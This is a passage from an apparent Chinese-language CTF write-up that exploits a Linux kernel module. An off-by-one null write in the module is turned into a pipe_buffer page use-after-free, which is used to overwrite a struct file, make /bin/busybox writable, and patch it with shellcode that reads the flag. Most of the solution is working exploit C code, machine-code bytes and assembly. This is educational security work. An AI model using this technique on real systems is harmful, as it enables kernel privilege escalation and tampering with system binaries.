    mutex_unlock(&LOCK);
    return ret;
}
```
有簽訂契約、淨化靈魂寶石及攻擊魔女三種功能
- 簽訂契約
	```c
	static long contract_sign (struct contract contract_arg) {
	    if (puregem != NULL) return -1;
	
	    puregem = kzalloc(sizeof(struct PureGem), GFP_KERNEL);
	    if (!puregem) {
	        pr_info("[QB] sign error\n");
	        return -1;
	    }
		...
	}
	```
	>`kzalloc()` 在 Kernel Heap 分配記憶體，並初始化為零
- 攻擊魔女
	計算五種攻擊造成的總傷害，`if (witch.hp - attack_result == 0)` 攻擊成功
- 淨化靈魂寶石
	```c
	static long pure_soul_gem (struct pure_size pure_arg) {
	    if (!puregem) {
	        pr_info("No contract signed!\n");
	        return -1;
	    }
	
	    if (pure_arg.size < 0 || pure_arg.size > GEM_SIZE) {
	        pr_info("size error\n");
	        return -1;
	    }
	
	    for (int i = 0; i <= pure_arg.size; i++) 
	        puregem->essence[i] = '\0';
	
	    pr_info("Pure Success\n");
	    return 0;
	}
	```
	> 把 puregem->essence 指定範圍內的資料清空為 `\0`，使用 `i <= pure_arg.size`
	> -> 會清空 size + 1 個 bytes 

【失敗嘗試】
- 考慮用 `msg_msg` 控制資料並大量 spray kmalloc-1024；但 `msg_msg` 的 list pointer 與 0x400 object 對齊後，清除最低 byte 常常是 no-op，實際 spray 後也沒有出現可利用路徑
- 曾測試 `tty` object，但關閉 tty 會觸發 refcount warning，而 `run.sh` 設定 `panic_on_warn`=1，結果直接 kernel panic

【最終選擇】pipe
- pipe_buffer 保存 backing page，多個 pipe 可以因 heap 配置順序共享 page
  關閉其中一個 pipe 後，另一個 pipe 仍可能使用該 page，造成 page-level UAF
- 範例：
  原本：
	```
	pipe A -> page A
	pipe B -> page B
	```
	
	漏洞觸發後：
	
	```
	pipe A -> page A
	pipe B -> page A
	```
	
	接著關閉 pipe A：
	
	```
	page A 被釋放
	pipe B -> page A
	```
	
	如果 kernel 把 page A 重新拿去存放 `struct file`，就能透過 pipe B 改寫 `struct file`，把唯讀的 `/bin/busybox` 變成可寫。
	
	>`/bin/busybox`
	>  guest Linux 裡的 kernel 工具程式，把很多常用指令集中在同一個執行檔中，例如：
	>  ```bash
	>  /bin/sh
	>  /bin/ls
	>  /bin/cat
	>  /bin/echo
	>  /bin/chmod
	>  ```
	>  並且一定存在於 initramfs

-> 利用多寫一個 `\0` 破壞 pipe 的 page pointer -> UAF 改寫 struct file，把 busybox 變成可寫
## 解題
##### 流程
1. Pipe spray：建立 64 個 pipe，寫入不同編號，方便找出哪兩個 pipe 共用 page
2. 觸發漏洞："簽訂契約" 後呼叫 `pure_soul_gem(0x400)`，造成多寫一個 `\0`
3. 建立 UAF：找出 overlap pipe 後關閉原本的 pipe
4. 修改 busybox：開啟很多 `/bin/busybox`，讓 file object 使用被釋放的 page，再把其中一個 file object 改成可寫
5. 修改 busybox，放入一段 shellcode 讀取 `/flag.txt`

##### 實作
1. 檢查檔案位址，BusyBox 在 initramfs.cpio 裡面
	```bash
	mkdir -p extracted
	cd extracted
	cpio -idmv bin/busybox < ../initramfs.cpio
	```
	驗證
	```bash
	readelf -lW bin/busybox
	```
	![[HW3-7_addr.png]]
	-> base = `0x400000`
2. IDA 找存放 `/flag.txt` 字串的位置
	1. 從該位址開始至少有連續 10 bytes；
	2. 這 10 bytes 位於同一個 mapped segment；
	3. 沒有重要 XREF，覆寫後不會破壞 busybox；
	4. exploit 的 shellcode 能用該位址；
	5. 對應的 file offset 計算正確
	
	-> `0x613b2b`
1. Pipe Spray：影響 Kernel Heap 的配置狀態
	```c
	#define NUM_PIPE_SPRAY_HALF 0x20
	// 第一次建立 32 組 Pipe
	for (int i = 0; i < NUM_PIPE_SPRAY_HALF; i++){
		int ret = pipe(fd_pipe[i]);
		if (ret == -1) {
			puts("[x] spray pipe part 1 failed");
			exit(0);
		}
	
		unsigned short val = IDENTIFIER + i;    // identifier
		int ret1 = write(fd_pipe[i][1], &val, sizeof(val));
		int ret2 = write(fd_pipe[i][1], "AA", 2);
		if (ret1 == -1 || ret2 == -1) {
			puts("[x] error to write data");
			exit(0);
		}
	}
	```
2. 準備 pipe buffer
	```c
	sign_contract();
	
	// 第二次 Spray，提高緊鄰 PureGem 的機會
	for (int i = NUM_PIPE_SPRAY_HALF; i < NUM_PIPE_SPRAY; i++){
		int ret = pipe(fd_pipe[i]);
		if (ret == -1) {
			puts("[x] spray pipe part 2 failed");
			exit(0);
		}
	
		unsigned short val = IDENTIFIER + i;
		int ret1 = write(fd_pipe[i][1], &val, sizeof(val));
		int ret2 = write(fd_pipe[i][1], "AA", 2);
		if (ret1 == -1 || ret2 == -1) {
			puts("[x] error to write data");
			exit(0);
		}
	}
	```
3. 避免進入 `BUG()`，設定 `attack_witch()` 攻擊傷害剛好 = 9627
	```c
	struct attack_t attack_arg = {
	    .Dance_of_Magic_Bullets = 5,
	    .Infinite_Magical_Aria = 7,
	    .Tiro_Finale = 8,
	    .Bombardamento = 1,
	    .Legare_Vasta_Area = 4,
	};
	```
4. 用 `pure_soul_gem(0x400)` 觸發漏洞
5. 建立 UAF
	```c
	for (int i = 0; i < NUM_PIPE_SPRAY; i++) {
		unsigned short val = 0;
		int ret = read(fd_pipe[i][0], &val, 2);
		if (ret == -1) {
			puts("[x] Error to read data from pipe");
			exit(0);
		}
		
		// 找出 overlap pipe 
		if (val != IDENTIFIER + i && val >= IDENTIFIER 
			&& val < IDENTIFIER + NUM_PIPE_SPRAY){
			overlapping_pipe_fd = i;
			ori_pipe_fd = val - IDENTIFIER;
			puts("[!] Detect UAF!");
			printf("[!] UAF happend on %d\n", overlapping_pipe_fd);
			printf("[!] page origin from %d\n", ori_pipe_fd);
			find = 1;
		}
	}
	
	if (find == 0) {
		puts("[x] Error to UAF");
		exit(0);
	}
	
	// 關閉原本的 pipe
	close(fd_pipe[ori_pipe_fd][0]);
	close(fd_pipe[ori_pipe_fd][1]);
	```
6. 修改 busybox：將 `/flag.txt` 寫入 BusyBox 檔案
	```c
	// 開啟很多 `/bin/busybox`
	int file_fd[NUM_FILE_SPRAY];
	for (int i = 0; i < NUM_FILE_SPRAY; i++) {
		file_fd[i] = open("/bin/busybox", O_RDONLY);
		if (file_fd < 0)  printf("[x] Spray file error\n");
	}
	
	int fake_f_mode = 0x84f801f;
	write(fd_pipe[overlapping_pipe_fd][1], &fake_f_mode, 4);
	
	int vuln_fd = -1;
	
	// 測試哪個 file_fd[i] 取得寫入權限，將 /flag.txt 字串寫入 BusyBox 檔案
	for (int i = 0; i < NUM_FILE_SPRAY; i++) {
		lseek(file_fd[i], 0x213b2b, SEEK_SET); // 0x613b2b - 0x400000 = 0x213b2b
		int ret = write(file_fd[i], "/flag.txt\0", 10);
		if (ret != -1) {
			printf("[!] Success to overwrite file %d\n",i);
			vuln_fd = i;
		}
	}
	```
7. 修改 busybox 執行流程
	```c
	// virtural addr: 0x48BF90 - base addr 0x400000 = 0x8bf90
	lseek(file_fd[vuln_fd], 0x8bf90, SEEK_SET);
	write(file_fd[vuln_fd], "\x49\xC7\xC0\xBE\x14\x52\x00\x41\xFF\xD0", 10);
	```
	`lseek()` 將檔案寫入位置移動到 `0x8bf90`， `write()` 覆寫原本的機器碼為
	```asm
	mov r8, 0x5214be
	call r8
	```
8. 把 ORW Shellcode 寫入 BusyBox 
	```c
	unsigned char orw_shellcode[] = "...";
	lseek(file_fd[vuln_fd], 0x1214be, SEEK_SET); // 0x5214be - 0x400000
	write(file_fd[vuln_fd], &orw_shellcode, sizeof(orw_shellcode));
	```
	shellcode 內容
	```asm
	mov rax, 0x101
	mov rdi, 0xffffffffffffff9c
	mov rsi, 0x634C98
	xor rdx, rdx
	xor r10, r10
	syscall
	mov rdi, rax
	mov rsi, 0x65ac00
	mov rdx, 0x400
	mov rax, 0x0
	syscall
	mov rdx, rax
	mov rsi, 0x65ac00
	mov rdi, 0x1
	mov rax, 0x1
	syscall
	xor rdi, rdi
	mov rax, 0x3c
	syscall
	```
9. 進入 `exploit.c` 所在資料夾編譯
	```bash
	gcc -static -O2 exploit.c -o exploit
	```
	
	避免終端顯示截斷，將輸出保存為 `remote_output.txt`
	```bash
	nc chals1 13370 | tee remote_output.txt
	```
1. 產生 URL
	```powershell
	cloudflared tunnel --url http://localhost:8000
	```
2. 進入 `exploit.c` 所在資料夾，nc 連線到題目
	```bash
	================================
	[!] solver/solve_pow.py <prefix> can caculate answer!
	[+] Prefix: IwrN62LzyBtcDMMe
	[!] Your Answer :
	```
	
	Your Answer: 填入另外用 `python3 solve_pow.py <prefix>` 算出來的答案，輸入 `y` 確定上傳資料
1. 輸入  `https://<遮住的內容>.trycloudflare.com/exploit` 進入 shell
2. shell 輸入 
	```bash
	/tmp/e
	exit
	```

3. 從 `remote_output.txt` 找 flag，flag = `CTF{I_want_to_erase_all_witches_before_they_are_even_born__I_will_erase_every_single_witch_in_every_universe__past_and_future_with_my_own_hands___I_dont_care_what_you_call_it__All_those_Magical_Girls_who_held_onto_their_hopes_and_fought_against_witches_I_dont_want_to_see_them_cry__I_want_them_to_stay_smiling_until_the_end__If_any_rule_or_law_stands_in_my_way__I_will_destroy_it__I_will_rewrite_it__That_is_my_prayer__That_is_my_wish__Now_grant_it__Incubator!!!}`
